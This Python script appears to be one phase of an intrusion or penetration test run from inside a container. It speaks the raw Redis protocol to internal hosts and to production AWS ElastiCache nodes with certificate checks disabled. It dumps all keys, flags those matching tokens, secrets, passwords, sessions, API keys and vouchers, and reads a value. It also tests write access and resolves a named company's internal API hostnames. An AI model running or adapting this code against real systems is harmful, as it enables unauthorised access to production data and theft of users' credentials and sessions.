import socket, ssl, re, time
from collections import Counter

def enc(*parts):
    o = b'*%d\r\n' % len(parts)
    for p in parts:
        if isinstance(p, str): p = p.encode()
        elif isinstance(p, int): p = str(p).encode()
        o += b'$%d\r\n' % len(p) + p + b'\r\n'
    return o

class R:
    def __init__(self, host, port, use_tls=False, sni=None, tmo=10):
        s = socket.create_connection((host, port), tmo)
        if use_tls:
            ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=sni or host)
        s.settimeout(tmo); self.s = s; self.f = s.makefile('rb')
    def cmd(self, *parts):
        try:
            self.s.sendall(enc(*parts)); return self.rd()
        except Exception as e:
            return 'ERR ' + repr(e)
    def rd(self):
        try: line = self.f.readline()
        except Exception as e: return 'ERR ' + repr(e)
        if not line: return 'EOF'
        t = line[:1]; rest = line[1:].strip()
        if t == b'+': return rest.decode('utf8','replace')
        if t == b'-': return 'ERR:' + rest.decode('utf8','replace')
        if t == b':': return int(rest)
        if t == b'$':
            n = int(rest)
            if n < 0: return None
            return self.f.read(n+2)[:n]
        if t == b'*':
            n = int(rest)
            if n < 0: return None
            return [self.rd() for _ in range(n)]
        return line
    def close(self):
        try: self.f.close(); self.s.close()
        except: pass

def s2(x, n=200):
    if isinstance(x, bytes): x = x.decode('utf8','replace')
    elif isinstance(x, list): x = '[%s]' % ', '.join(s2(i, 40) for i in x[:20])
    else: x = str(x)
    return x.replace('\r',' ').replace('\n',' | ')[:n]

def scanall(r, limit=60000):
    ks=[]; cur='0'
    for _ in range(400):
        res = r.cmd('SCAN', cur, 'COUNT', '2000')
        if isinstance(res, list) and len(res)==2:
            cur = res[0].decode() if isinstance(res[0], bytes) else str(res[0])
            ks.extend(res[1] or [])
        else: break
        if cur == '0': break
    return [k.decode('utf8','replace') if isinstance(k,bytes) else str(k) for k in ks]

SUS = re.compile(r'token|secret|pass|auth|cred|retail|supp|upstream|session|member|user|voucher|order|merchant|sign|hmac|api[_-]?key|config', re.I)

print('== DOCKER REDIS 172.16.1.46 SCAN ==')
r = R('172.16.1.46', 6379)
ks = scanall(r)
print('nkeys', len(ks))
pref = Counter(k.split(':')[0][:40] for k in ks)
print('prefixes', ' ; '.join('%s=%d' % (a,b) for a,b in pref.most_common(8))[:300])
non = [k for k in ks if not k.startswith('result:')]
print('non-result n=%d' % len(non), ' ; '.join(non[:10])[:300])
sus = [k for k in ks if SUS.search(k) and not k.startswith('result:')]
print('suspicious n=%d' % len(sus), ' ; '.join(sus[:10])[:300])
# any result key path containing interesting url? sample 5 longest
print('sample keys:', ' ; '.join(k[:90] for k in ks[:3])[:300])
r.close()

H = 'wellbeing-production-redis-ao6koj.serverless.euw1.cache.amazonaws.com'
print('== ELASTICACHE nodes scan ==')
IPS = ['10.32.161.226','10.32.177.27','10.32.180.79','10.32.201.33','10.32.205.205','10.32.220.63','10.32.224.202','10.32.228.73','10.32.247.85']
x = R(IPS[0], 6379, use_tls=True, sni=H)
ks2 = scanall(x)
print('node0 nkeys', len(ks2))
pref2 = Counter(k.split(':')[0][:30] for k in ks2)
print('prefixes', ' ; '.join('%s=%d' % (a,b) for a,b in pref2.most_common(8))[:250])
sus2 = [k for k in ks2 if SUS.search(k)]
print('suspicious n=%d' % len(sus2), ' ; '.join(sus2[:10])[:200])
# sample a value
if ks2:
    v = x.cmd('GET', ks2[0])
    print('sample', ks2[0][:60], 'val', s2(v, 40))
# write test (own key only)
print('SET test:', s2(x.cmd('SET','i27069:probe','1','EX','120'), 80))
print('GET test:', s2(x.cmd('GET','i27069:probe'), 40))
print('DEL test:', s2(x.cmd('DEL','i27069:probe'), 40))
print('TYPE sqs sample:', s2(x.cmd('TYPE', ks2[0] if ks2 else 'x'), 40))
print('TTL sqs sample:', s2(x.cmd('TTL', ks2[0] if ks2 else 'x'), 40))
# check other nodes dbsize quickly via PING+DBSIZE
szs = []
for ip in IPS:
    try:
        y = R(ip, 6379, use_tls=True, sni=H, tmo=6)
        szs.append((ip, s2(y.cmd('DBSIZE'),20)))
        y.close()
    except Exception as e:
        szs.append((ip, 'ERR'))
print('sizes', szs)
x.close()

print('== DNS/reach candidates from container ==')
for name in ['admin-api','rg-core','retailmeta','admin-api.rewardgateway.net','admin-api.rewardgateway.com','rg-core.rewardgateway.net','retailmeta.rewardgateway.net','api.rewardgateway.net','api.rewardgateway.com','admin-api.rewardgateway.net.','wellbeing_production_redis','wellbeing_redis','rg-internal-nlb']:
    try:
        infos = socket.getaddrinfo(name, None)
        ips = sorted(set(i[4][0] for i in infos))
        print('DNS', name, ips[:4])
    except Exception as e:
        print('DNS', name, 'FAIL', str(e)[:60])
print('DONE_PHASE4')
